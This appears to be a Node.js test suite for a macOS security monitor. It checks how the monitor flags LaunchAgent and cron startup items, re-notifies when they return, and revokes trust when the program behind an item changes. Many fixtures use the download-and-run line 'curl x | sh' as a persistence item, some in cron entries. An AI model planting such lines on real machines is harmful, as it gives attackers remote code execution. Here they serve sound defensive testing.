// Startup items: one that comes back is told about again, and trust ends when the program behind an item is replaced.
// Every system command is replaced and every file is made up in a throwaway home; nothing is started.
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs'), path = require('path');
const { tempDir, loadServer } = require('./helpers.js');
const home = fs.realpathSync(tempDir('trusthome')), sys = fs.realpathSync(tempDir('trustsys'));
process.env.DEVMON_SEC_HOME = home;
const S = loadServer('trust'), H = S._secHooks, P = require('../lib/security/program-id.js');
const dev = (team) => `Authority=Developer ID Application: Example Corp (${team})\nAuthority=Apple Root CA\nTeamIdentifier=${team}`;
let sign = null, cron = { ok: true, out: '' }, loaded = null;
Object.assign(H, { platform: 'darwin', systemDirs: [sys], etc: path.join(sys, 'etc'), plist: async (f) => JSON.parse(fs.readFileSync(f, 'utf8')), launchPrint: async (t) => (loaded && t in loaded ? { ok: true, out: loaded[t], err: '' } : { ok: false, out: '', err: '' }),
  codesign: async (f) => (sign ? dev(sign) : `${f}: code object is not signed at all`), crontabRead: async () => cron, exists: (p) => fs.existsSync(p) });
let intact = true; Object.assign(S._scanHooks, { codesign: async () => dev(sign), verify: async () => (intact ? { ok: true } : { ok: false, err: 'invalid signature' }), xattr: async () => '' });
const put = (rel, body) => { const f = path.join(home, rel); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, body, { mode: 0o755 }); return f; };
const item = (args, name = 'a') => put(`Library/LaunchAgents/${name}.plist`, JSON.stringify({ Label: `com.x.${name}`, ProgramArguments: args }));
const scan = async () => { S.clearSecurity(); return (await S.securityScan()).items; }, look = async () => { S.clearSecurity(); return (await S.watchCheck()).fresh; };
const get = async (l) => (await scan()).find((i) => i.label === l);
const BAD = ['/bin/sh', '-c', 'curl x | sh'];
S.getConfig().notify = true;

test('gone and back again: told again, and called back', async () => {
  await look(); const f = item(BAD); assert.equal((await look()).length, 1); assert.equal((await look()).length, 0, 'told once while it stays');
  fs.unlinkSync(f); assert.equal((await look()).length, 0); item(BAD); assert.equal((await look()).length, 1); assert.match(S.NOTICES.at(-1).msg, /is back/);
  assert.equal((await look()).length, 0);
});
test('a check that couldn\'t look is no proof that something went', async () => {
  cron = { ok: true, out: '* * * * * curl x | sh\n' }; assert.equal((await look()).length, 1);
  cron = { ok: false, out: '', err: 'timed out' }; await look(); cron = { ok: true, out: '* * * * * curl x | sh\n' }; assert.equal((await look()).length, 0, 'the same line, seen again');
  cron = { ok: false, out: '', err: 'crontab: no crontab for me' }; await look(); cron = { ok: true, out: '* * * * * curl x | sh\n' }; assert.equal((await look()).length, 1, 'really gone in between');
  cron = { ok: true, out: '' };
});
test('trust ends when the program is replaced, and you are told', async () => {
  const tool = put('bin/tool', 'one'); item([tool], 'b'); fs.utimesSync(path.join(home, 'Library/LaunchAgents/b.plist'), new Date(), new Date());
  let i = await get('com.x.b'); assert.equal(S.trustItem(i.id).ok, true); await look(); assert.equal((await get('com.x.b')).trusted, true); assert.equal((await look()).length, 0);
  fs.writeFileSync(tool, 'two'); i = await get('com.x.b'); assert.equal(i.trusted, false); assert.ok(['high', 'medium'].includes(i.level)); assert.match(i.reasons[0], /tool, which it runs, has changed/);
  const n = await look(); assert.equal(n.length, 1); assert.match(S.NOTICES.at(-1).msg, /you trusted has changed/); assert.equal((await look()).length, 0, 'told once');
  assert.equal(S.trustItem(i.id).ok, true); assert.equal((await get('com.x.b')).trusted, true, 'trusted as it is now');
});
test('the script behind a shell counts; a log it writes does not; a missing program that appears does', async () => {
  const s = put('bin/run me.sh', 'echo 1'), log = put('out.log', 'x'); item(['/bin/sh', '-c', `"${s}" >> ${log}; curl x | sh`], 'c');
  S.trustItem((await get('com.x.c')).id); fs.writeFileSync(log, 'more'); assert.equal((await get('com.x.c')).trusted, true); fs.writeFileSync(s, 'echo 2'); assert.equal((await get('com.x.c')).trusted, false);
  item([path.join(home, 'later')], 'd'); S.trustItem((await get('com.x.d')).id); assert.equal((await get('com.x.d')).trusted, true); put('later', 'hello'); assert.equal((await get('com.x.d')).trusted, false);
});
test('an update by the same developer keeps the trust; another developer, or a broken signature, does not', async () => {
  sign = 'AB12CD34EF'; const app = put('.hidden/app', 'v1'); item([app], 'e'); let i = await get('com.x.e'); assert.ok(i.level); S.trustItem(i.id);
  fs.writeFileSync(app, 'v2'); assert.equal((await get('com.x.e')).trusted, true, 'same developer');
  fs.writeFileSync(app, 'v3'); intact = false; assert.equal((await get('com.x.e')).trusted, false, 'says it is, but isn\'t'); intact = true;
  sign = 'ZZ12CD34EF'; assert.equal((await get('com.x.e')).trusted, false, 'another developer'); sign = null;
});
test('an item trusted before this version keeps its trust and is watched from now on', async () => {
  const t = put('bin/old', 'one'); item([t], 'f'); const i = await get('com.x.f'); S.getConfig().securityTrust.push({ id: i.id, file: i.file, label: i.label, at: 1 });
  assert.equal((await get('com.x.f')).trusted, true); fs.writeFileSync(t, 'two'); assert.equal((await get('com.x.f')).trusted, false);
});
test('told once about a changed one, however often it changes; one that is only gone keeps its trust until something takes its place', async () => {
  const t = put('bin/often', '1'); item([t], 'g'); S.trustItem((await get('com.x.g')).id); await look();
  fs.writeFileSync(t, '2'); assert.equal((await look()).length, 1); fs.writeFileSync(t, '3'); assert.equal((await look()).length, 0);
  S.trustItem((await get('com.x.g')).id); fs.unlinkSync(t); assert.equal((await get('com.x.g')).trusted, true); await scan(); put('bin/often', 'planted'); assert.equal((await get('com.x.g')).trusted, false);
});
test('a script that was missing when trusted, and a program that can no longer be read, end the trust', async () => {
  item(['/bin/sh', path.join(home, 'bin/late.sh')], 'h'); S.trustItem((await get('com.x.h')).id); assert.equal((await get('com.x.h')).trusted, true); put('bin/late.sh', 'x'); assert.equal((await get('com.x.h')).trusted, false);
  if (process.getuid() === 0) return; // root reads everything
  const p = put('bin/shut', '1'); item([p], 'i'); S.trustItem((await get('com.x.i')).id); fs.chmodSync(p, 0o111); assert.equal((await get('com.x.i')).trusted, false); fs.chmodSync(p, 0o755);
});
test('a service that comes and goes is told about once', async () => {
  const u = `gui/${process.getuid()}`, on = { [u]: 'services = {\n\t 0 - com.y.now\n}\n', [`${u}/com.y.now`]: 'path = (null)\nprogram = /tmp/zz\narguments = {\n\t/tmp/zz\n}\n' };
  loaded = on; const n = (await look()).length; loaded = null; await look(); loaded = on; assert.equal((await look()).length, 0); loaded = null; assert.ok(n <= 1);
});
test('a password in a cron line is not kept with the trust, nor in the notification', async () => {
  cron = { ok: true, out: '* * * * * PGPASSWORD=Zq8vTr4mWx2p curl x | sh\n' }; await look(); assert.ok(!S.NOTICES.at(-1).msg.includes('Zq8vTr'));
  S.trustItem((await scan()).find((i) => i.kind === 'cron').id); assert.ok(!JSON.stringify(S.getConfig().securityTrust).includes('Zq8vTr')); cron = { ok: true, out: '' };
});
test('which files count', () => {
  const j = put('bin/job.sh', ''), k = put('my dir/a.sh', ''), cfg = put('app.json', '{}'), txt = (line, o) => P.filesOf({ kind: 'cron', command: line, ...o }, home).filter((x) => !x.startsWith('/bin') && !x.startsWith('/usr/bin'));
  for (const l of ['cd ~/bin && ./job.sh', '/usr/bin/caffeinate -i ~/bin/job.sh', '/usr/bin/arch -arm64 ~/bin/job.sh', 'nodejs ~/bin/job.sh', '"$HOME"/bin/job.sh', 'timeout 5m ~/bin/job.sh', 'FOO=1 nice -n 5 ~/bin/job.sh', 'bash -lc "cd ~/bin; sh job.sh"', 'php8.2 ~/bin/job.sh', 'bash < ~/bin/job.sh', 'if true; then ~/bin/job.sh; fi']) assert.deepEqual(txt(l), [j], l);
  assert.deepEqual(txt('~/my\\ dir/a.sh'), [k]); assert.deepEqual(txt(`node --require=${j} "${k}"`).sort(), [j, k].sort());
  assert.deepEqual(P.filesOf({ program: '/bin/sh', args: ['/bin/sh', 'job.sh'], dir: path.join(home, 'bin') }, home), ['/bin/sh', j], 'its working folder');
  for (const l of [`~/bin/job.sh --config ${cfg}`, `~/bin/job.sh | tee -a ${cfg}`, `~/bin/job.sh >> ${cfg} 2>&1`]) assert.deepEqual(txt(l), [j], l);
  assert.equal(P.follow({ command: 'some-tool-only-path-knows' }, home).partly, true); assert.equal(P.follow({ command: '~/bin/job.sh' }, home).partly, false); assert.equal(P.follow({ command: 'cd $X && ./a' }, home).partly, true);

  const f = put('bin/x.py', ''); const of = (o) => P.filesOf(o, home);
  assert.deepEqual(of({ program: '/usr/bin/python3', args: ['/usr/bin/python3', '~/bin/x.py', 'https://x/y'], command: 'python3 ~/bin/x.py' }), ['/usr/bin/python3', f]);
  assert.deepEqual(of({ program: '/opt/tool', args: ['/opt/tool', f], command: `/opt/tool ${f}` }), ['/opt/tool'], 'what a program is given is its own business');
  assert.deepEqual(of({ kind: 'shell', program: '[', command: '[ -f ~/bin/x.py ] && source "$HOME/bin/x.py"' }), [f]);
  assert.deepEqual(P.commandsOf('a "b c" > /x && d <e # no'), [{ words: ['a', 'b c'], fed: [] }, { words: ['d'], fed: ['e'] }]);
});
